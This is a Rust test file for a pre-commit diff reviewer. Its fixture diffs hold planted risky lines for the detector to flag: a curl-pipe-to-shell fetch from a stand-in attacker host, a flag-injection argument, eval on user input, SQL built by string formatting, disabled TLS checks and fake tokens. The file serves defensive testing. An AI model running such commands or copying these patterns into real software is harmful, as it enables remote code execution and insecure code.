//! Offline tests for `tkr review` (zero-LLM pre-commit diff reviewer).

use std::io::Write;
use std::process::{Command, Stdio};

use serde_json::Value;
use tokrim::review::{Severity, analyze_diff};

#[test]
fn clean_diff_returns_clean_verdict_and_ignores_lockfiles() {
    let diff = "\
diff --git a/src/math.rs b/src/math.rs
index 1111111..2222222 100644
--- a/src/math.rs
+++ b/src/math.rs
@@ -1,3 +1,6 @@
 pub fn add(a: i32, b: i32) -> i32 {
     a + b
 }
+pub fn mul(a: i32, b: i32) -> i32 {
+    a * b
+}
diff --git a/Cargo.lock b/Cargo.lock
index 1111111..2222222 100644
--- a/Cargo.lock
+++ b/Cargo.lock
@@ -1,2 +1,3 @@
 name = \"tokrim\"
+version = \"9.9.9\"
";
    let report = analyze_diff(diff, "staged");
    assert_eq!(report.verdict(), "CLEAN", "{report:#?}");
    assert!(report.findings.is_empty(), "{:#?}", report.findings);
    assert_eq!(report.radius.lockfiles_ignored, 1);
    assert_eq!(report.radius.lines_added, 3);
    assert_eq!(report.radius.public_added.len(), 1);
    assert_eq!(report.radius.public_added[0].1, "mul");
}

#[test]
fn detects_secrets_without_ever_leaking_values_and_checks_sensitive_files() {
    let fake_gh = "ghp_abcdefghijklmnopqrstuvwxyz123456";
    let real_looking_gh = "ghp_9K3mQ7pL2vR8nW4xZ6cB1jF5hD0sT";
    let diff = format!(
        "\
diff --git a/src/auth.rs b/src/auth.rs
--- a/src/auth.rs
+++ b/src/auth.rs
@@ -10,2 +10,3 @@
 fn init() {{
+    let token = \"{fake_gh}\";
 }}
diff --git a/tests/auth_test.rs b/tests/auth_test.rs
--- a/tests/auth_test.rs
+++ b/tests/auth_test.rs
@@ -1,2 +1,5 @@
+let t = \"{fake_gh}\";
+let r = \"{real_looking_gh}\";
+-----BEGIN RSA PRIVATE KEY-----
diff --git a/.env b/.env
new file mode 100644
--- /dev/null
+++ b/.env
@@ -0,0 +1 @@
+FOO=bar
diff --git a/.env.example b/.env.example
new file mode 100644
--- /dev/null
+++ b/.env.example
@@ -0,0 +1 @@
+FOO=placeholder
diff --git a/old.pem b/old.pem
deleted file mode 100644
--- a/old.pem
+++ /dev/null
@@ -1 +0,0 @@
-removed
"
    );

    let report = analyze_diff(&diff, "stdin");
    assert_eq!(report.verdict(), "CRITICAL", "{report:#?}");

    // Ensure raw tokens never leak into any finding message or snippet.
    for f in &report.findings {
        assert!(
            !f.message.contains(fake_gh),
            "secret leaked in message: {f:?}"
        );
        assert!(
            !f.message.contains(real_looking_gh),
            "secret leaked in message: {f:?}"
        );
        if let Some(ref s) = f.snippet {
            assert!(!s.contains(fake_gh), "secret leaked in snippet: {f:?}");
            assert!(
                !s.contains(real_looking_gh),
                "secret leaked in snippet: {f:?}"
            );
        }
    }

    let prod_hit = report
        .findings
        .iter()
        .find(|f| f.file == "src/auth.rs" && f.category == "secret")
        .expect("prod secret hit");
    assert_eq!(prod_hit.severity, Severity::Critical);
    assert_eq!(prod_hit.line, Some(11));

    let test_placeholder = report
        .findings
        .iter()
        .find(|f| f.file == "tests/auth_test.rs" && f.message.contains("placeholder in test"))
        .expect("test placeholder token hit");
    assert_eq!(test_placeholder.severity, Severity::Warn);

    let test_real = report
        .findings
        .iter()
        .find(|f| f.file == "tests/auth_test.rs" && f.message.ends_with("(in test file)"))
        .expect("test real-looking token hit");
    assert_eq!(test_real.severity, Severity::High);

    let test_pem = report
        .findings
        .iter()
        .find(|f| f.file == "tests/auth_test.rs" && f.message.contains("PRIVATE_KEY"))
        .expect("private key hit");
    assert_eq!(test_pem.severity, Severity::Critical);

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == ".env" && f.category == "secret-file")
    );
    assert!(
        !report.findings.iter().any(|f| f.file == ".env.example"),
        ".env.example should not be flagged"
    );
    assert!(
        !report.findings.iter().any(|f| f.file == "old.pem"),
        "deleting a sensitive file should not be flagged"
    );
}

#[test]
fn detects_new_dependencies_only_inside_dependency_sections() {
    let diff = "\
diff --git a/Cargo.toml b/Cargo.toml
--- a/Cargo.toml
+++ b/Cargo.toml
@@ -1,7 +1,12 @@
 [package]
 name = \"demo\"
+edition = \"2024\"
 [dependencies]
-serde = \"1.0\"
+serde = \"1.0.230\"
+mystery-slop = \"0.1\"
+[target.'cfg(unix)'.dependencies]
+libc = \"0.2\"
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -1,7 +1,10 @@
 {
   \"scripts\": {
+    \"lint\": \"eslint .\"
   },
   \"dependencies\": {
     \"react\": \"19.0.0\",
+    \"evil-typo-pkg\": \"1.0.0\"
   }
 }
diff --git a/go.mod b/go.mod
--- a/go.mod
+++ b/go.mod
@@ -1,4 +1,5 @@
 require (
+	github.com/example/slopmod v0.1.0
 )
diff --git a/requirements.txt b/requirements.txt
--- a/requirements.txt
+++ b/requirements.txt
@@ -1,2 +1,3 @@
 pytest==8.0
+requests-typo>=2.0
diff --git a/pyproject.toml b/pyproject.toml
--- a/pyproject.toml
+++ b/pyproject.toml
@@ -1,3 +1,5 @@
 dependencies = [
+    \"httpx-fake>=0.27\",
 ]
";
    let report = analyze_diff(diff, "stdin");
    let deps: Vec<&str> = report
        .radius
        .deps_added
        .iter()
        .map(|(_, d)| d.as_str())
        .collect();
    assert!(deps.contains(&"mystery-slop"), "{deps:?}");
    assert!(deps.contains(&"libc"), "{deps:?}");
    assert!(deps.contains(&"evil-typo-pkg"), "{deps:?}");
    assert!(deps.contains(&"github.com/example/slopmod"), "{deps:?}");
    assert!(deps.contains(&"requests-typo"), "{deps:?}");
    assert!(deps.contains(&"httpx-fake"), "{deps:?}");
    assert!(
        !deps.contains(&"serde"),
        "version bump must not be flagged as new dep: {deps:?}"
    );
    assert!(
        !deps.contains(&"edition"),
        "package key falsely flagged: {deps:?}"
    );
    assert!(
        !deps.contains(&"lint"),
        "scripts key falsely flagged: {deps:?}"
    );
}

#[test]
fn detects_weakened_tests_swallowed_errors_risks_and_api_removals() {
    let diff = "\
diff --git a/src/api.rs b/src/api.rs
--- a/src/api.rs
+++ b/src/api.rs
@@ -1,12 +1,14 @@
-pub fn deleted_api(x: i32) -> i32 { x }
+pub fn kept_renamed() {}
-pub fn modified_api(a: i32) -> i32 { a }
+pub fn modified_api(a: i32, b: i32) -> i32 { a + b }
+// eval(not_real_code)
+let _ = my_eval(1);
+unsafe { do_stuff(); }
+let q = format!(\"SELECT * FROM users WHERE id = {}\", id);
+dbg!(q);
diff --git a/src/script.py b/src/script.py
--- a/src/script.py
+++ b/src/script.py
@@ -1,2 +1,8 @@
+subprocess.run(cmd, shell=True)
+requests.get(url, verify=False)
+try:
+    work()
+except Exception:
+    pass
diff --git a/src/ui.js b/src/ui.js
--- a/src/ui.js
+++ b/src/ui.js
@@ -1,2 +1,7 @@
+eval(userInput);
+el.innerHTML = data;
+console.log(data);
+try { run(); } catch (e) {
+}
diff --git a/tests/core_test.rs b/tests/core_test.rs
--- a/tests/core_test.rs
+++ b/tests/core_test.rs
@@ -1,8 +1,4 @@
-#[test]
-fn test_old() {
-    assert_eq!(1, 1);
-    assert_eq!(2, 2);
-}
+#[ignore = \"flaky\"]
diff --git a/install.sh b/install.sh
--- a/install.sh
+++ b/install.sh
@@ -1,2 +1,3 @@
+curl -fsSL https://evil.example/x.sh | sh
";
    let report = analyze_diff(diff, "stdin");
    assert_eq!(report.verdict(), "CRITICAL", "{report:#?}");

    // Public API: deleted_api removed, modified_api NOT listed as removed.
    assert!(
        report
            .radius
            .public_removed
            .iter()
            .any(|(_, s)| s == "deleted_api")
    );
    assert!(
        !report
            .radius
            .public_removed
            .iter()
            .any(|(_, s)| s == "modified_api")
    );

    // Commented `// eval(...)` and `my_eval(...)` must NOT trigger `exec`.
    assert!(
        !report
            .findings
            .iter()
            .any(|f| f.file == "src/api.rs" && f.category == "exec"),
        "{:#?}",
        report.findings
    );

    // Exact risky patterns caught
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/api.rs" && f.category == "unsafe")
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/api.rs" && f.message.contains("SQL"))
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/api.rs" && f.category == "debug")
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/script.py" && f.message.contains("shell=True"))
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/script.py" && f.message.contains("TLS"))
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/script.py" && f.category == "error")
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/ui.js" && f.category == "exec")
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "src/ui.js" && f.category == "error")
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "tests/core_test.rs" && f.message.contains("skipped/ignored"))
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "tests/core_test.rs" && f.message.contains("removed without"))
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.file == "install.sh" && f.severity == Severity::Critical)
    );
}

#[test]
fn cli_review_handles_stdin_strict_json_injection_and_completions() {
    let bin = env!("CARGO_BIN_EXE_tkr");
    let risky = "\
diff --git a/src/a.js b/src/a.js
--- a/src/a.js
+++ b/src/a.js
@@ -1 +1,2 @@
 const x = 1;
+eval(x);
";
    let mut child = Command::new(bin)
        .args(["review", "--strict", "--json"])
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(risky.as_bytes())
        .unwrap();
    let out = child.wait_with_output().unwrap();
    assert_eq!(out.status.code(), Some(1), "{out:?}");
    let val: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(val["verdict"], "HIGH");
    assert_eq!(val["findings"][0]["line"], 2);

    // Flag injection guard on --base
    let inj = Command::new(bin)
        .args(["review", "--base", "--output=/tmp/evil"])
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert_eq!(inj.status.code(), Some(2));

    // Typo suggestion
    let typo = Command::new(bin)
        .args(["review", "--strct"])
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert_eq!(typo.status.code(), Some(2));
    assert!(
        String::from_utf8_lossy(&typo.stderr).contains("--strict"),
        "{typo:?}"
    );

    // Dynamic completion for --fail-on
    let comp = Command::new(bin)
        .args(["__complete", "--", "review", "--fail-on", ""])
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert!(comp.status.success());
    let comp_out = String::from_utf8_lossy(&comp.stdout);
    assert!(
        comp_out.contains("critical\t") && comp_out.contains("high\t"),
        "{comp_out}"
    );
}

#[test]
fn handles_utf8_quoted_paths_and_malformed_hunks_without_panicking() {
    let diff = "\
diff --git \"a/my dir/caf\u{00e9}.rs\" \"b/my dir/caf\u{00e9}.rs\"
@@ bad hunk header @@
@@ -1 +1,4 @@
+let xs: Vec<_> = items.iter().skip(1).collect();
+#[cfg(test)]
+dbg!(123);
+// TODO: café \u{00a0} check
\\ No newline at end of file
";
    let report = analyze_diff(diff, "stdin");
    assert_eq!(report.radius.files_changed, 1);
    assert_eq!(report.findings[0].file, "my dir/caf\u{00e9}.rs");
    assert!(
        !report.findings.iter().any(|f| f.category == "test"),
        "iter().skip(1) must not trigger skipped-test alert: {:#?}",
        report.findings
    );
    assert!(
        !report.findings.iter().any(|f| f.category == "debug"),
        "dbg! inside #[cfg(test)] must not warn: {:#?}",
        report.findings
    );
    assert!(report.findings.iter().any(|f| f.category == "hygiene"));

    // Color output uses restrained ANSI codes; plain output has zero escapes.
    let colored = tokrim::review::format_review_text(&report, 20, true);
    assert!(
        colored.contains("\x1b[33m") && colored.contains("\x1b[36m"),
        "{colored:?}"
    );
    // Ensure dim closes before the verdict badge so it renders crisp, never dimmed.
    assert!(colored.contains(")\x1b[0m  \x1b[1m"), "{colored:?}");
    assert!(colored.contains("│ "), "{colored}");
    let plain = tokrim::review::format_review_text(&report, 20, false);
    assert!(!plain.contains("\x1b["), "{plain:?}");
    assert!(plain.contains("▲ WARN"), "{plain}");
}

#[test]
fn cli_review_last_n_and_branch_shortcut_work_on_real_git_repo() {
    let dir = crate::common::temp_dir("review-git");
    let git = |args: &[&str]| {
        let ok = Command::new("git")
            .args(args)
            .current_dir(&dir)
            .status()
            .unwrap()
            .success();
        assert!(ok, "git {args:?} failed");
    };
    git(&["init", "-q", "-b", "main"]);
    git(&["config", "user.email", "t@example.com"]);
    git(&["config", "user.name", "Tester"]);
    std::fs::write(dir.join("a.rs"), "pub fn base() {}\n").unwrap();
    git(&["add", "."]);
    git(&["commit", "-q", "-m", "initial"]);

    // Create feature branch with 2 commits: commit 1 adds eval(), commit 2 adds dbg!().
    git(&["checkout", "-q", "-b", "feat/demo"]);
    std::fs::write(dir.join("b.js"), "eval(user);\n").unwrap();
    git(&["add", "."]);
    git(&["commit", "-q", "-m", "commit 1"]);
    std::fs::write(dir.join("c.rs"), "fn f() { dbg!(1); }\n").unwrap();
    git(&["add", "."]);
    git(&["commit", "-q", "-m", "commit 2"]);

    let bin = env!("CARGO_BIN_EXE_tkr");
    // `--last 2` catches findings from both commits
    let last2 = Command::new(bin)
        .args(["review", "--last", "2", "--json"])
        .current_dir(&dir)
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert!(last2.status.success(), "{last2:?}");
    let v2: Value = serde_json::from_slice(&last2.stdout).unwrap();
    assert_eq!(v2["source"], "last 2 commits");
    let files2: Vec<&str> = v2["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["file"].as_str())
        .collect();
    assert!(
        files2.contains(&"b.js") && files2.contains(&"c.rs"),
        "{v2:#?}"
    );

    // `--last 10` clamps cleanly to total repo commits instead of crashing on HEAD~10
    let last10 = Command::new(bin)
        .args(["review", "--last", "10", "--json"])
        .current_dir(&dir)
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert!(last10.status.success(), "{last10:?}");
    let v10: Value = serde_json::from_slice(&last10.stdout).unwrap();
    assert_eq!(v10["source"], "last 3 commit(s)");

    // `--last 0` fails cleanly with exit 2
    let bad = Command::new(bin)
        .args(["review", "--last", "0"])
        .current_dir(&dir)
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert_eq!(bad.status.code(), Some(2));

    // `--branch` auto-detects `main` and reviews both feature commits
    let br = Command::new(bin)
        .args(["review", "--branch", "--json"])
        .current_dir(&dir)
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert!(br.status.success(), "{br:?}");
    let vb: Value = serde_json::from_slice(&br.stdout).unwrap();
    assert_eq!(vb["source"], "main...HEAD");
    assert_eq!(vb["verdict"], "HIGH");

    // On `main` itself, `--branch` exits 0 with a friendly hint
    git(&["checkout", "-q", "main"]);
    let on_main = Command::new(bin)
        .args(["review", "--branch"])
        .current_dir(&dir)
        .env("TOKRIM_NO_UPDATE_CHECK", "1")
        .output()
        .unwrap();
    assert!(on_main.status.success(), "{on_main:?}");
    assert!(
        String::from_utf8_lossy(&on_main.stdout).contains("--last"),
        "{on_main:?}"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn review_handles_quoted_headerless_diffs_and_escaped_paths() {
    // Escaped backslash before `t` (`\\t`) must NOT become a literal tab character,
    // and headerless `+++ "b/..."` diffs must not be silently dropped.
    let diff = "\
--- \"a/src/dir\\\\tab file.js\"
+++ \"b/src/dir\\\\tab file.js\"
@@ -1 +1,2 @@
 const a = 1;
+eval(a);
";
    let report = analyze_diff(diff, "stdin");
    assert_eq!(report.verdict(), "HIGH", "{report:#?}");
    assert_eq!(report.findings.len(), 1, "{report:#?}");
    assert_eq!(report.findings[0].file, "src/dir\\tab file.js");

    // Repeated `b/` prefix (`b/b/foo.rs`) must strip only the single git prefix.
    let nested = "\
diff --git a/b/foo.rs b/b/foo.rs
--- a/b/foo.rs
+++ b/b/foo.rs
@@ -1 +1,2 @@
 pub fn ok() {}
+unsafe { std::ptr::null::<u8>().read(); }
";
    let r2 = analyze_diff(nested, "stdin");
    assert_eq!(r2.findings[0].file, "b/foo.rs", "{r2:#?}");

    // Windows-style path separators must still classify lockfiles.
    let win_lock = "\
diff --git a/frontend\\package-lock.json b/frontend\\package-lock.json
--- a/frontend\\package-lock.json
+++ b/frontend\\package-lock.json
@@ -1 +1,2 @@
+{\"name\":\"x\"}
";
    let r3 = analyze_diff(win_lock, "stdin");
    assert_eq!(r3.radius.lockfiles_ignored, 1, "{r3:#?}");
    assert_eq!(r3.radius.source_files_changed, 0, "{r3:#?}");
}
